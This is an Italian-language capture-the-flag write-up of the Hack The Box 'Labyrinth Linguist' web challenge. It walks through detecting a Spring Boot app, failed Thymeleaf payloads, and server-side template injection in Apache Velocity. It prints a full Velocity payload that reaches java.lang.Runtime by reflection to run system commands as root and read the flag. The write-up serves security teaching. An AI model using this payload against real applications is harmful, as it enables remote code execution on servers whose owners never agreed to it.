# Labyrinth Linguist — Writeup

- **Piattaforma:** Hack The Box (Cyber Apocalypse 2024)
- **Categoria:** Web
- **Difficoltà:** Easy
- **Vulnerabilità:** SSTI (Server-Side Template Injection) su Apache Velocity → RCE
- **Target:** `http://154.57.164.82:30146` (istanza temporanea)
- **Flag:** `HTB{f13ry_t3mpl4t35_fr0m_th3_d3pth5!!_fd589ffc4eda0779140096494755cf0c}`

---

## 1. Ricognizione

Il target rispondeva solo in **HTTP** (non HTTPS), nonostante la porta alta.

```bash
./01_banner_grab.sh http://154.57.164.82:30146
# HTTP/1.1 200 - Content-Type: text/plain - header Server nascosto
```

Scansione con Nuclei ([03_nuclei_scan.sh](03_nuclei_scan.sh)):

```
[favicon-detect:spring-boot]      .../favicon.ico
[springboot-actuator:favicon]     .../favicon.ico
[spring-detect]                   .../error
```

→ Stack **Spring Boot (Java)**. Gli endpoint Actuator risultavano però chiusi
(`/actuator` → 404) e Nikto non ha prodotto nulla di sfruttabile (solo header
di sicurezza mancanti e falsi positivi dovuti al fatto che l'app risponde 200
a quasi tutto).

## 2. Analisi dell'applicazione

La pagina principale è un form che "traduce" testo:

```html
<form class="fire-form" action="" method="post">
  <input class="fire-form-input" type="text" name="text" value="">
</form>
<h2 class="fire">Example text</h2>
```

Inviando il parametro `text` via POST, il valore viene riflesso dentro l'`<h2>`.
Due test hanno definito la natura del punto di iniezione ([09_find_sink.sh](09_find_sink.sh)):

- Inviando `<b>xyz</b>` → tornava **intatto, non escaped** → l'input finisce
  nell'output **raw** (niente HTML-encoding).
- Inviando `${7*7}`, `[[${7*7}]]`, `__${7*7}__::.x` → **riflessi letterali**,
  nessuna valutazione, sempre HTTP 200.

## 3. Il vicolo cieco: non era Thymeleaf

Essendo Spring Boot, la prima ipotesi era **Thymeleaf** (il template engine di
default). Sono stati provati tutti i payload SSTI classici di Thymeleaf
(preprocessing `__${...}__::.x`, inline `[[...]]` e `[(...)]`): **tutti inerti**.

La svolta è arrivata verificando i writeup della challenge: il motore **non è
Thymeleaf ma Apache Velocity**. La sintassi è completamente diversa
(`#set($x)` e `$variabili`, non `${...}`), ed è questo il motivo per cui ogni
payload Thymeleaf veniva stampato tale e quale.

Lezione: **identificare il template engine prima di scegliere il payload.**
Il default del framework non è una certezza.

## 4. Conferma SSTI (Velocity)

```bash
./12_velocity_confirm.sh
```

Payload:

```velocity
#set($run=7*7)$run
```

Risposta:

```html
<h2 class="fire">49</h2>
```

→ L'espressione viene **valutata lato server**. SSTI confermata.

## 5. Da SSTI a RCE

Velocity permette di raggiungere `java.lang.Runtime` via reflection ed eseguire
comandi di sistema. Payload finale ([13_velocity_rce.sh](13_velocity_rce.sh)):

```velocity
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($ex=$rt.getRuntime().exec('<COMANDO>'))
$ex.waitFor()
#set($is=$ex.getInputStream())
#set($sc=$x.class.forName('java.util.Scanner').getConstructor($x.class.forName('java.io.InputStream')).newInstance($is))
#set($sc=$sc.useDelimiter('\A'))
$sc.next()
```

### Quirk di Velocity incontrato
Il primo tentativo leggeva l'output riga per riga con un `#foreach` +
`readLine()`, ma andava in **loop infinito** stampando la stessa riga centinaia
di volte. Causa: in Velocity `#set($var = null)` **viene ignorato** (la
variabile mantiene il valore precedente). Quindi quando `readLine()` restituisce
`null` a fine stream, `$line` resta valorizzato e la condizione `#if($line)`
rimane vera per sempre.

Soluzione: leggere tutto l'output **in un colpo solo** con
`java.util.Scanner` usando il delimitatore `\A` (inizio input), che cattura
l'intero stream fino a EOF.

## 6. Esecuzione comandi e flag

```bash
./13_velocity_rce.sh "id"
# 0uid=0(root) gid=0(root) groups=0(root)      -> RCE come ROOT

./13_velocity_rce.sh "ls /"
# ... app  bin  ...  flag.txt  home ...

./13_velocity_rce.sh "cat /flag.txt"
# HTB{f13ry_t3mpl4t35_fr0m_th3_d3pth5!!_fd589ffc4eda0779140096494755cf0c}
```

> Lo `0` in testa all'output è il valore di ritorno di `$ex.waitFor()` (exit code
> del processo), stampato perché la chiamata è dentro un contesto che Velocity
> renderizza.

---

## Timeline degli script usati

| Fase | Script | Esito |
|------|--------|-------|
| Ricognizione | `01_banner_grab.sh`, `03_nuclei_scan.sh`, `11_nikto_scan.sh` | Stack = Spring Boot |
| Analisi del sink | `05_fetch_body.sh`, `09_find_sink.sh` | Parametro `text`, output unescaped |
| Test Thymeleaf (vicolo cieco) | `06`–`10` | Payload inerti → motore sbagliato |
| Identificazione motore | ricerca writeup | Apache Velocity |
| Conferma SSTI | `12_velocity_confirm.sh` | `7*7` → `49` |
| Exploit RCE | `13_velocity_rce.sh` | Flag come root |

## Takeaway
1. **Enumera il template engine reale**, non fidarti del default del framework.
2. Distingui **riflessione unescaped (XSS)** da **valutazione server-side (SSTI)**:
   un `<b>` che passa raw non implica che `${...}` venga eseguito.
3. Conosci i **quirk del motore**: in Velocity il `#set` a `null` è no-op, quindi
   leggi gli stream in un'unica operazione invece che in loop.

## Riferimenti
- https://crypto-cat.gitbook.io/ctf-writeups/2024/htb-cyber-apocalypse/web/labyrinth_linguist
- https://ctftime.org/writeup/38741
- CVE-2020-13936 (Apache Velocity SSTI)
